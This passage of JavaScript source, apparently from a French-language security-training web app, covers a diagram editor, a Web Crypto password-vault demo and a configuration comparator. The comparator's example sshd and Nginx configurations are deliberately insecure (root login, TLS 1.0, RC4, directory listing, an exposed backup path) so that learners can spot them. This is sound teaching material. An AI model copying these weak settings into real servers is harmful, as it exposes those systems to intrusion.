          const g = e.target.closest('[data-n],[data-z],[data-l],[data-rz]'); if (!g) { if (sel) { sel = null; draw(); } return; }
          const [x, y] = pt(e);
          if (g.dataset.rz) { const z = d.zones.find(k => k.id === g.dataset.rz); drag = { z, rz: 1, x0: x, y0: y, w: z.w, h: z.h }; }
          else if (g.dataset.l) { sel = 'l' + g.dataset.l; draw(); return; }
          else if (g.dataset.n && mode === 'lier') { const id = g.dataset.n; if (!lienDe) { lienDe = id; draw(); } else if (lienDe !== id) { if (!d.liens.some(([a, b]) => (a === lienDe && b === id) || (a === id && b === lienDe))) d.liens.push([lienDe, id]); lienDe = null; save(); earn('architecte-reseau'); draw(); } else { lienDe = null; draw(); } return; }
          else if (g.dataset.n) { const n = d.noeuds.find(k => k.id === g.dataset.n); drag = { o: n, dx: x - n.x, dy: y - n.y, id: n.id }; }
          else { const z = d.zones.find(k => k.id === g.dataset.z); drag = { o: z, dx: x - z.x, dy: y - z.y, id: z.id, zone: 1, enfants: d.noeuds.filter(n => n.x >= z.x && n.x <= z.x + z.w && n.y >= z.y && n.y <= z.y + z.h).map(n => [n, n.x - z.x, n.y - z.y]) }; }
          drag.bouge = 0; S.setPointerCapture(e.pointerId); e.preventDefault();
        };
        S.onpointermove = e => {
          if (!drag) return; const [x, y] = pt(e); drag.bouge++;
          if (drag.rz) { drag.z.w = Math.max(80, drag.w + x - drag.x0); drag.z.h = Math.max(60, drag.h + y - drag.y0); }
          else { drag.o.x = Math.round(Math.max(0, Math.min(W - (drag.zone ? drag.o.w : 0), x - drag.dx))); drag.o.y = Math.round(Math.max(0, Math.min(Hh - (drag.zone ? drag.o.h : 0), y - drag.dy))); (drag.enfants || []).forEach(([n, ox, oy]) => { n.x = drag.o.x + ox; n.y = drag.o.y + oy; }); }
          S.innerHTML = svg();
        };
        S.onpointerup = S.onpointercancel = () => { if (!drag) return; const d0 = drag; drag = null; save(); if (!d0.bouge && d0.id) sel = d0.id; draw(); };
        H.$$('[data-mo]', v).forEach(b => b.onclick = () => { mode = b.dataset.mo; lienDe = null; draw(); });
        H.$('#dg-add', v).onchange = e => { const t = e.target.value; if (!t) return; const n = { id: uid(), t, x: 80 + Math.round(Math.random() * 300), y: 60 + Math.round(Math.random() * 280), n: NT[t][1] }; d.noeuds.push(n); sel = n.id; save(); draw(); };
        H.$('#dg-zone', v).onclick = () => { const z = { id: uid(), x: 40, y: 40, w: 220, h: 150, n: prompt('Nom de la zone :', 'Administration') || 'Zone', c: '#bb6bd9' }; d.zones.push(z); sel = z.id; save(); draw(); };
        H.$('#dg-mod', v).onchange = e => { const m = DMOD[e.target.value]; if (!m || (d.noeuds.length && !confirm('Remplacer le schéma actuel ?'))) return draw(); Object.assign(d, structuredClone(m)); sel = null; save(); draw(); };
        H.$('#dg-vider', v).onclick = () => { if (!confirm('Tout effacer ?')) return; d.noeuds = []; d.liens = []; d.zones = []; sel = null; save(); draw(); };
        const nom = H.$('#dg-nom', v); if (nom) nom.oninput = () => { it.n = nom.value; save(); H.$('.dg-zone-svg', v).innerHTML = svg(); draw(); H.$('#dg-nom', v).focus(); const n2 = H.$('#dg-nom', v); n2.setSelectionRange(n2.value.length, n2.value.length); };
        const col = H.$('#dg-col', v); if (col) col.oninput = () => { it.c = col.value; save(); draw(); };
        const sup = H.$('#dg-sup', v); if (sup) sup.onclick = () => { if (lien) d.liens.splice(+sel.slice(1), 1); else if (d.zones.includes(it)) d.zones = d.zones.filter(z => z !== it); else { d.noeuds = d.noeuds.filter(n => n !== it); d.liens = d.liens.filter(([a, b]) => a !== it.id && b !== it.id); } sel = null; save(); draw(); };
        const svgTexte = () => { const sv = svg().replace(/ (data-\w+|class)="[^"]*"/g, ''); return sv; };
        H.$('#dg-svgdl', v).onclick = () => { telecharger('architecture.svg', svgTexte(), 'image/svg+xml'); log('Diagramme réseau exporté'); };
        H.$('#dg-png', v).onclick = () => { const img = new Image(); img.onload = () => { const c = document.createElement('canvas'); c.width = W * 2; c.height = Hh * 2; c.getContext('2d').drawImage(img, 0, 0, c.width, c.height); c.toBlob(b => { const a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = 'architecture.png'; a.click(); }); }; img.src = 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(svgTexte()); log('Diagramme réseau exporté'); };
        if (auditDiag(d)[0]?.[0] === 'ok' && d.noeuds.length >= 5) earn('reseau-propre');
      };
      draw();
    },
  });

  /* ======================= 47. COFFRE DE MOTS DE PASSE (DÉMO) ======================= */
  const KV = 'h51-coffre', ITER = 600000;
  const b64 = u => btoa(String.fromCharCode(...new Uint8Array(u))), deb64 = s => Uint8Array.from(atob(s), c => c.charCodeAt(0)), hex = u => [...new Uint8Array(u)].map(b => b.toString(16).padStart(2, '0')).join('');
  async function cle(mdp, sel, it) { const base = await crypto.subtle.importKey('raw', new TextEncoder().encode(mdp), 'PBKDF2', false, ['deriveKey']); return crypto.subtle.deriveKey({ name: 'PBKDF2', salt: sel, iterations: it, hash: 'SHA-256' }, base, { name: 'AES-GCM', length: 256 }, false, ['encrypt', 'decrypt']); }
  async function chiffrer(k, obj) { const iv = crypto.getRandomValues(new Uint8Array(12)), ct = await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, k, new TextEncoder().encode(JSON.stringify(obj))); return { iv: b64(iv), ct: b64(ct) }; }
  async function dechiffrer(k, iv, ct) { return JSON.parse(new TextDecoder().decode(await crypto.subtle.decrypt({ name: 'AES-GCM', iv: deb64(iv) }, k, deb64(ct)))); }
  const MOTS = ['abricot', 'baleine', 'cactus', 'dauphin', 'ecureuil', 'falaise', 'girafe', 'hibou', 'igloo', 'jardin', 'koala', 'lagune', 'marmotte', 'nuage', 'orage', 'panda', 'quartz', 'renard', 'sapin', 'tortue', 'volcan', 'wagon', 'yaourt', 'zebre', 'antenne', 'boussole', 'citron', 'domino', 'eclair', 'fusee', 'galaxie', 'harpe', 'iceberg', 'jungle', 'kayak', 'lanterne', 'mangue', 'navire', 'olive', 'pirate', 'radar', 'satellite', 'tambour', 'univers', 'vanille', 'violon', 'xylophone', 'zeppelin', 'bambou', 'castor', 'dragon', 'etoile', 'flamant', 'grotte', 'horloge', 'ile', 'jaguar', 'lavande', 'meteore', 'noisette', 'ocean', 'papillon', 'renne', 'serpent'];
  const alea = n => { const u = new Uint32Array(1); let x; do { crypto.getRandomValues(u); x = u[0]; } while (x >= Math.floor(2 ** 32 / n) * n); return x % n; };
  const JEUX = { min: 'abcdefghijklmnopqrstuvwxyz', maj: 'ABCDEFGHIJKLMNOPQRSTUVWXYZ', chi: '0123456789', sym: '!#$%&*+-=?@^_~.,;:' };
  function entropie(m) { if (!m) return 0; let n = 0; if (/[a-z]/.test(m)) n += 26; if (/[A-Z]/.test(m)) n += 26; if (/\d/.test(m)) n += 10; if (/[^a-zA-Z0-9]/.test(m)) n += 20; let e = m.length * Math.log2(n || 1); if (/^(password|motdepasse|azerty|qwerty|123456|admin|soleil|bonjour)/i.test(m)) e = Math.min(e, 10); if (/(.)\1{2,}/.test(m)) e *= .8; return Math.round(e); }
  const force = e => e < 40 ? ['très faible', '#eb5757'] : e < 60 ? ['faible', '#f2994a'] : e < 80 ? ['correct', '#f2c94c'] : ['robuste', '#6fcf7f'];
  H.view('coffre', {
    title: 'Gestionnaire de mots de passe (démo)', icon: 'coffre', sub: 'Apprendre les bonnes pratiques de stockage', zone: 'Cabinet pro',
    render(v) {
      const g = lire('h51-coffre-gen', { long: 20, min: 1, maj: 1, chi: 1, sym: 1, phrase: 0, mots: 5 });
      let K = null, items = null, voir = {}, gen = '';
      const coffre = () => lire(KV, null);
      const generer = () => { if (g.phrase) return Array.from({ length: g.mots }, () => MOTS[alea(MOTS.length)]).join('-'); const pool = Object.keys(JEUX).filter(k => g[k]).map(k => JEUX[k]).join('') || JEUX.min; return Array.from({ length: g.long }, () => pool[alea(pool.length)]).join(''); };
      const entGen = () => g.phrase ? Math.round(g.mots * Math.log2(MOTS.length)) : Math.round(g.long * Math.log2(Object.keys(JEUX).filter(k => g[k]).reduce((a, k) => a + JEUX[k].length, 0) || 26));
      gen = generer();
      const ecrireCoffre = async () => { const c = coffre(); Object.assign(c, await chiffrer(K, items)); ecrire(KV, c); };
      const draw = msg => {
        const c = coffre(), eg = entGen(), [fn, fc] = force(eg);
        const genHTML = `<div class="card"><h3>🎲 Générateur</h3><div class="cf-gen"><code id="cf-g">${esc(gen)}</code><button class="btn" id="cf-copier">📋</button><button class="btn" id="cf-re">🔁</button></div><div class="meter"><i style="width:${Math.min(100, eg / 1.28)}%;background:${fc}"></i></div><p class="hint">${eg} bits d'entropie · ${fn}. Tirage avec <code>crypto.getRandomValues</code>, sans biais de modulo.</p>
          <div class="row" style="gap:10px;flex-wrap:wrap"><label class="row" style="gap:4px;margin:0"><input type="checkbox" data-g="phrase" ${g.phrase ? 'checked' : ''}> phrase de passe</label>${g.phrase ? `<label>mots <input type="range" min="3" max="8" data-g="mots" value="${g.mots}"> ${g.mots}</label>` : `<label>longueur <input type="range" min="8" max="64" data-g="long" value="${g.long}"> ${g.long}</label>${[['min', 'a-z'], ['maj', 'A-Z'], ['chi', '0-9'], ['sym', '#$%']].map(([k, n]) => `<label class="row" style="gap:3px;margin:0"><input type="checkbox" data-g="${k}" ${g[k] ? 'checked' : ''}>${n}</label>`).join('')}`}</div></div>`;
        const theorie = `<div class="card"><h3>📚 Comment stocker un mot de passe ?</h3><table class="pro-tab"><tr><th>Méthode</th><th>Pour « soleil2024 »</th><th>Verdict</th></tr><tr><td>En clair</td><td><code>soleil2024</code></td><td>🚨 lisible par quiconque accède à la base</td></tr><tr><td>MD5 sans sel</td><td><code>${H.md5 ? H.md5(new TextEncoder().encode('soleil2024')).slice(0, 20) + '…' : '…'}</code></td><td>🚨 trop rapide, tables précalculées</td></tr><tr><td>SHA-256 + sel</td><td><code>sel unique par compte</code></td><td>⚠️ mieux, mais encore trop rapide à tester</td></tr><tr><td>Argon2id, scrypt, bcrypt, PBKDF2</td><td><code>lent et salé</code></td><td>✅ fonctions faites pour ça (côté serveur)</td></tr></table>
          <p class="hint">Un gestionnaire de mots de passe fait autre chose : il <b>chiffre</b> tes mots de passe (il doit pouvoir te les rendre) avec une clé dérivée de ton mot de passe maître. Ici : PBKDF2-SHA-256 avec ${ITER.toLocaleString('fr-FR')} itérations (recommandation OWASP), puis AES-256-GCM.</p></div>`;
        const avert = '<div class="rp-bulle rpb-ko">⚠️ Démonstration pédagogique : n\'y mets jamais tes vrais mots de passe. Utilise un vrai gestionnaire (Bitwarden, KeePassXC…).</div>';
        let corps;
        if (!c) corps = `<div class="grid2"><div class="card"><h3>🔐 Créer le coffre</h3><p>Choisis un mot de passe maître. C'est le seul à retenir : s'il est perdu, le coffre est illisible (personne ne peut le récupérer).</p><label class="pro-f"><span>Mot de passe maître</span><input type="password" id="cf-m1" autocomplete="new-password"></label><div class="meter"><i id="cf-mb" style="width:0"></i></div><p class="hint" id="cf-mt">Au moins 12 caractères. Une phrase de passe est idéale.</p><label class="pro-f"><span>Confirmation</span><input type="password" id="cf-m2" autocomplete="new-password"></label><button class="btn primary" id="cf-creer">Créer le coffre</button></div>${genHTML}</div>${theorie}`;
        else if (!K) corps = `<div class="grid2"><div class="card"><h3>🔒 Coffre verrouillé</h3><label class="pro-f"><span>Mot de passe maître</span><input type="password" id="cf-m" autocomplete="current-password"></label><div class="row" style="gap:6px"><button class="btn primary" id="cf-ouvrir">Déverrouiller</button><button class="btn" id="cf-detruire">🗑️ Détruire le coffre</button></div><p class="hint">Le déverrouillage prend un peu de temps : c'est voulu, chaque essai coûte autant à un attaquant.</p></div>
          <div class="card"><h3>🔬 Sous le capot</h3><p class="hint">Voici exactement ce qui est enregistré dans ton navigateur :</p><pre class="out">sel        : ${esc(hex(deb64(c.sel)))}\nitérations : ${c.it}\niv         : ${esc(hex(deb64(c.iv)))}\nchiffré    : ${esc(c.ct.slice(0, 120))}…</pre><p class="hint">Aucun mot de passe en clair, pas même le maître. Sans lui, ces octets sont inutilisables.</p></div></div>${theorie}`;
        else {
          const reut = {}; items.forEach(x => { reut[x.mdp] = (reut[x.mdp] || 0) + 1; });
          const faibles = items.filter(x => entropie(x.mdp) < 60).length, dbl = items.filter(x => reut[x.mdp] > 1).length;
          corps = `<div class="stats"><div class="stat"><b>${items.length}</b><span>entrées</span></div><div class="stat"><b style="color:${faibles ? '#f2994a' : 'inherit'}">${faibles}</b><span>faibles</span></div><div class="stat"><b style="color:${dbl ? '#eb5757' : 'inherit'}">${dbl}</b><span>réutilisés</span></div></div>
            <div class="grid2"><div class="card"><div class="row" style="justify-content:space-between"><h3 style="margin:0">🔓 Coffre ouvert</h3><button class="btn" id="cf-verr">🔒 Verrouiller</button></div>
              ${items.map((x, i) => { const e = entropie(x.mdp), [n, cc] = force(e); return `<div class="cf-e"><div><b>${esc(x.site)}</b><small>${esc(x.id)}</small></div><code>${voir[i] ? esc(x.mdp) : '••••••••••'}</code><span class="tag" style="background:${cc}33;color:${cc}">${n}${reut[x.mdp] > 1 ? ' · réutilisé' : ''}</span><span><button class="icon-btn" data-vo="${i}">${voir[i] ? '🙈' : '👁️'}</button><button class="icon-btn" data-cp="${i}">📋</button><button class="icon-btn" data-su="${i}">🗑️</button></span></div>`; }).join('') || '<p class="hint">Coffre vide.</p>'}
              <h4>➕ Nouvelle entrée</h4><div class="pro-form"><label class="pro-f"><span>Site</span><input id="cf-site" placeholder="exemple.fr"></label><label class="pro-f"><span>Identifiant</span><input id="cf-id"></label><label class="pro-f large"><span>Mot de passe</span><div class="row" style="gap:6px;margin:0"><input id="cf-mdp" style="flex:1"><button class="btn" id="cf-usegen">🎲 Générer</button></div></label></div><button class="btn primary" id="cf-ajout">Ajouter (chiffré)</button></div>
            <div>${genHTML}<div class="card"><h3>🔬 Sous le capot</h3><pre class="out">sel : ${esc(hex(deb64(c.sel)))}\niv  : ${esc(hex(deb64(c.iv)))} (nouveau à chaque sauvegarde)\nchiffré : ${esc(c.ct.slice(0, 90))}…</pre><p class="hint">À chaque modification, tout le coffre est rechiffré avec un nouvel IV. La clé n'existe qu'en mémoire et disparaît quand tu verrouilles ou quittes la salle.</p></div></div></div>${theorie}`;
        }
        v.innerHTML = tete('Gestionnaire de mots de passe', 'Un vrai coffre chiffré qui fonctionne entièrement dans ton navigateur avec la Web Crypto API, pour comprendre comment fonctionnent les gestionnaires de mots de passe : dérivation de clé, chiffrement authentifié, entropie, réutilisation.', '#6fcf7f') + avert + bulle(msg) + corps;
        // générateur
        const cpg = H.$('#cf-copier', v); if (cpg) cpg.onclick = () => { navigator.clipboard?.writeText(gen); H.toast?.('📋 Copié'); };
        const reg = H.$('#cf-re', v); if (reg) reg.onclick = () => { gen = generer(); draw(); };
        H.$$('[data-g]', v).forEach(i => i[i.type === 'range' ? 'oninput' : 'onchange'] = () => { g[i.dataset.g] = i.type === 'checkbox' ? (i.checked ? 1 : 0) : +i.value; ecrire('h51-coffre-gen', g); gen = generer(); draw(); });
        const m1 = H.$('#cf-m1', v); if (m1) m1.oninput = () => { const e = entropie(m1.value), [n, cc] = force(e); H.$('#cf-mb', v).style.cssText = `width:${Math.min(100, e / 1.28)}%;background:${cc}`; H.$('#cf-mt', v).textContent = `${e} bits · ${n}${m1.value.length < 12 ? ' · trop court' : ''}`; };
        const cr = H.$('#cf-creer', v); if (cr) cr.onclick = async () => { const a = H.$('#cf-m1', v).value, b = H.$('#cf-m2', v).value; if (a.length < 12) return draw(['ko', 'Au moins 12 caractères pour le mot de passe maître.']); if (a !== b) return draw(['ko', 'Les deux saisies ne correspondent pas.']); cr.disabled = true; cr.textContent = '⏳ Dérivation de la clé…'; const sel = crypto.getRandomValues(new Uint8Array(16)); K = await cle(a, sel, ITER); items = [{ site: 'exemple.fr', id: 'demo@exemple.fr', mdp: 'soleil2024' }]; ecrire(KV, { sel: b64(sel), it: ITER }); await ecrireCoffre(); log('Coffre de mots de passe de démonstration créé'); earn('coffre-fort'); draw(['ok', '✔ Coffre créé avec une entrée d\'exemple (volontairement faible). Remplace-la par un mot de passe généré.']); };
        const ou = H.$('#cf-ouvrir', v), mm = H.$('#cf-m', v); if (mm) mm.onkeydown = e => { if (e.key === 'Enter') ou.click(); };
        if (ou) ou.onclick = async () => { ou.disabled = true; ou.textContent = '⏳…'; try { const k = await cle(mm.value, deb64(c.sel), c.it); items = await dechiffrer(k, c.iv, c.ct); K = k; draw(); } catch { draw(['ko', '✘ Mot de passe maître incorrect : le déchiffrement AES-GCM échoue (l\'étiquette d\'authentification ne correspond pas).']); } };
        const dt = H.$('#cf-detruire', v); if (dt) dt.onclick = () => { if (confirm('Détruire définitivement le coffre ?')) { localStorage.removeItem(KV); draw(); } };
        const vr = H.$('#cf-verr', v); if (vr) vr.onclick = () => { K = null; items = null; voir = {}; draw(); };
        H.$$('[data-vo]', v).forEach(b => b.onclick = () => { voir[b.dataset.vo] = !voir[b.dataset.vo]; draw(); });
        H.$$('[data-cp]', v).forEach(b => b.onclick = () => { navigator.clipboard?.writeText(items[+b.dataset.cp].mdp); H.toast?.('📋 Copié'); });
        H.$$('[data-su]', v).forEach(b => b.onclick = async () => { items.splice(+b.dataset.su, 1); voir = {}; await ecrireCoffre(); draw(); });
        const ug = H.$('#cf-usegen', v); if (ug) ug.onclick = () => { H.$('#cf-mdp', v).value = gen; };
        const aj = H.$('#cf-ajout', v); if (aj) aj.onclick = async () => { const site = H.$('#cf-site', v).value.trim(), id = H.$('#cf-id', v).value.trim(), mdp = H.$('#cf-mdp', v).value; if (!site || !mdp) return draw(['ko', 'Site et mot de passe obligatoires.']); items.push({ site, id, mdp }); await ecrireCoffre(); gen = generer(); const ok = items.length >= 3 && items.every(x => entropie(x.mdp) >= 60) && new Set(items.map(x => x.mdp)).size === items.length; if (ok) earn('hygiene-mdp'); draw(['ok', `✔ Entrée chiffrée et enregistrée.${ok ? ' Coffre sain : aucun mot de passe faible ni réutilisé !' : ''}`]); };
      };
      draw();
    },
  });

  /* ======================= 48. COMPARATEUR DE CONFIGURATIONS ======================= */
  const CEX = {
    ssh: ['# sshd_config de référence (durci)\nPort 22\nProtocol 2\nPermitRootLogin no\nPasswordAuthentication no\nPubkeyAuthentication yes\nPermitEmptyPasswords no\nMaxAuthTries 3\nX11Forwarding no\nAllowTcpForwarding no\nClientAliveInterval 300\nClientAliveCountMax 2\nAllowGroups ssh-users', '# sshd_config du serveur srv-web-01\nPort 22\nPermitRootLogin yes\nPasswordAuthentication yes\nPubkeyAuthentication yes\nPermitEmptyPasswords no\nMaxAuthTries 10\nX11Forwarding yes\nAllowTcpForwarding no\nClientAliveInterval 300\nCiphers aes128-cbc,aes256-ctr'],
    nginx: ['server {\n    listen 443 ssl http2;\n    server_name app.valdorne.example;\n    server_tokens off;\n    ssl_protocols TLSv1.2 TLSv1.3;\n    add_header Strict-Transport-Security "max-age=31536000" always;\n    add_header X-Content-Type-Options nosniff always;\n    add_header Content-Security-Policy "default-src \'self\'" always;\n    autoindex off;\n    location / { proxy_pass http://127.0.0.1:8080; }\n}', 'server {\n    listen 443 ssl;\n    server_name app.valdorne.example;\n    server_tokens on;\n    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;\n    ssl_ciphers HIGH:RC4:!aNULL;\n    add_header X-Content-Type-Options nosniff always;\n    autoindex on;\n    location / { proxy_pass http://127.0.0.1:8080; }\n    location /backup { root /var/www; }\n}'],
  };
  function auditConf(t) {
    const R = [], kv = k => { const m = t.match(new RegExp('^\\s*' + k + '\\s+(.+)$', 'im')); return m ? m[1].trim() : null; }, a = (c, sev, msg) => { if (c) R.push([sev, msg]); };
    if (/^\s*(PermitRootLogin|PasswordAuthentication|PubkeyAuthentication)\b/im.test(t)) {
      a(/^yes$/i.test(kv('PermitRootLogin') || ''), 'critique', 'PermitRootLogin yes : connexion directe en root autorisée.');
      a(/^yes$/i.test(kv('PasswordAuthentication') || ''), 'moyenne', 'PasswordAuthentication yes : exposé à la force brute ; préfère les clés.');
      a(/^yes$/i.test(kv('PermitEmptyPasswords') || ''), 'critique', 'PermitEmptyPasswords yes : mots de passe vides acceptés.');
      a(/1/.test(kv('Protocol') || ''), 'critique', 'Protocol 1 : protocole SSH obsolète et cassé.');
      a(+(kv('MaxAuthTries') || 6) > 4, 'faible', `MaxAuthTries ${kv('MaxAuthTries') || '6 (défaut)'} : limite à 3 ou 4.`);
      a(/^yes$/i.test(kv('X11Forwarding') || ''), 'faible', 'X11Forwarding yes : inutile sur un serveur.');
      a(/cbc|3des|arcfour/i.test(kv('Ciphers') || ''), 'moyenne', 'Ciphers : algorithmes CBC ou obsolètes présents.');
      a(!kv('AllowGroups') && !kv('AllowUsers'), 'faible', 'Aucune restriction AllowGroups / AllowUsers.');
    }
    if (/server\s*\{|ssl_protocols|server_tokens/i.test(t)) {
      a(/server_tokens\s+on/i.test(t), 'faible', 'server_tokens on : la version de Nginx est affichée.');
      a(/ssl_protocols[^;]*\bTLSv1(\.1)?(?![.\d])/i.test(t), 'moyenne', 'ssl_protocols autorise TLS 1.0 ou 1.1.');
      a(/ssl_ciphers[^;]*(RC4|MD5|NULL|EXPORT|DES)/i.test(t), 'élevée', 'ssl_ciphers contient des suites cassées (RC4, MD5, NULL…).');
      a(/autoindex\s+on/i.test(t), 'moyenne', 'autoindex on : le contenu des dossiers est listé.');
      a(!/Strict-Transport-Security/i.test(t), 'faible', 'En-tête HSTS absent.');
      a(!/Content-Security-Policy/i.test(t), 'faible', 'En-tête Content-Security-Policy absent.');
    }
    a(/(password|passwd|secret|api_?key|token)\s*[=:]\s*['"]?[^\s'"$]{4,}/i.test(t), 'élevée', 'Un secret semble écrit en clair dans la configuration.');
    return R;
  }
  function diff(A, B) {
    const n = A.length, m = B.length, T = Array.from({ length: n + 1 }, () => new Uint16Array(m + 1));
    for (let i = n - 1; i >= 0; i--) for (let j = m - 1; j >= 0; j--) T[i][j] = A[i] === B[j] ? T[i + 1][j + 1] + 1 : Math.max(T[i + 1][j], T[i][j + 1]);
    const R = []; let i = 0, j = 0;
    while (i < n && j < m) { if (A[i] === B[j]) { R.push(['=', A[i], B[j]]); i++; j++; } else if (T[i + 1][j] >= T[i][j + 1]) R.push(['-', A[i++], '']); else R.push(['+', '', B[j++]]); }
    while (i < n) R.push(['-', A[i++], '']); while (j < m) R.push(['+', '', B[j++]]);
    // regroupe une suppression suivie d'un ajout en « modifié »
    const out = []; for (let k = 0; k < R.length; k++) { if (R[k][0] === '-' && R[k + 1]?.[0] === '+') { out.push(['~', R[k][1], R[k + 1][2]]); k++; } else out.push(R[k]); }
    return out;
  }
  H.view('comparateur', {
    title: 'Comparateur de configurations', icon: 'comparateur', sub: 'Repérer les différences et les erreurs', zone: 'Cabinet pro',
    render(v) {
      const K = 'h51-comparateur', s = lire(K, { a: CEX.ssh[0], b: CEX.ssh[1], ign: true }), save = () => ecrire(K, s);
      const draw = () => {
        const norm = t => t.split('\n').map(l => s.ign ? l.replace(/\s+/g, ' ').trim() : l).filter(l => !s.ign || (l && !l.startsWith('#')));
        const D = diff(norm(s.a), norm(s.b)), nd = D.filter(x => x[0] !== '=').length, RA = auditConf(s.a), RB = auditConf(s.b);
        const coul = { critique: '#eb5757', élevée: '#f2994a', moyenne: '#f2c94c', faible: '#56ccf2' };
        const aud = (R, t) => `<h4>${t} : ${R.length} problème(s)</h4>${R.map(([sev, m]) => `<div class="cmp-a" style="--c:${coul[sev]}"><b>${sev}</b> ${esc(m)}</div>`).join('') || '<p class="hint">✔ Rien à signaler.</p>'}`;
        v.innerHTML = tete('Comparateur de configurations', 'Colle une configuration de référence et une configuration à vérifier : les différences ligne à ligne s\'affichent côte à côte et un audit signale les réglages dangereux (sshd_config, Nginx, secrets en clair). Pratique pour repérer une dérive de configuration.', '#f2994a') +
          `<div class="card row" style="gap:6px;flex-wrap:wrap"><button class="btn" data-ex="ssh">🔐 Exemple sshd_config</button><button class="btn" data-ex="nginx">🌐 Exemple Nginx</button><button class="btn" id="cmp-inv">⇄ Inverser</button><label class="row" style="gap:4px;margin:0"><input type="checkbox" id="cmp-ign" ${s.ign ? 'checked' : ''}> ignorer commentaires et espaces</label></div>
          <div class="grid2"><div class="card"><h3>📗 Référence</h3><textarea id="cmp-a" rows="10" spellcheck="false">${esc(s.a)}</textarea></div><div class="card"><h3>📙 À vérifier</h3><textarea id="cmp-b" rows="10" spellcheck="false">${esc(s.b)}</textarea></div></div>
          <div class="card"><h3>🔀 Différences (${nd})</h3><div class="cmp-d">${D.map(([t, a, b]) => `<div class="cmp-l cmp-${t === '=' ? 'eq' : t === '-' ? 'del' : t === '+' ? 'add' : 'mod'}"><code>${t === '+' ? '' : esc(a)}</code><span>${t === '=' ? '' : t === '~' ? '≠' : t}</span><code>${t === '-' ? '' : esc(b)}</code></div>`).join('')}</div></div>
          <div class="grid2"><div class="card">${aud(RA, '📗 Référence')}</div><div class="card">${aud(RB, '📙 À vérifier')}</div></div>`;
        H.$$('[data-ex]', v).forEach(b => b.onclick = () => { [s.a, s.b] = CEX[b.dataset.ex]; save(); draw(); });
        H.$('#cmp-inv', v).onclick = () => { [s.a, s.b] = [s.b, s.a]; save(); draw(); };
        H.$('#cmp-ign', v).onchange = e => { s.ign = e.target.checked; save(); draw(); };
        ['a', 'b'].forEach(k => { const t = H.$('#cmp-' + k, v); t.oninput = () => { s[k] = t.value; save(); clearTimeout(t._t); t._t = setTimeout(() => { const pos = t.selectionStart; draw(); const n = H.$('#cmp-' + k, v); n.focus(); n.setSelectionRange(pos, pos); }, 600); }; });
        if (RB.length >= 3 && !draw.fait) { draw.fait = 1; log(`Comparateur : ${nd} différence(s), ${RB.length} problème(s) relevé(s)`); earn('derive-config'); }
      };
      draw();
    },
  });
})();
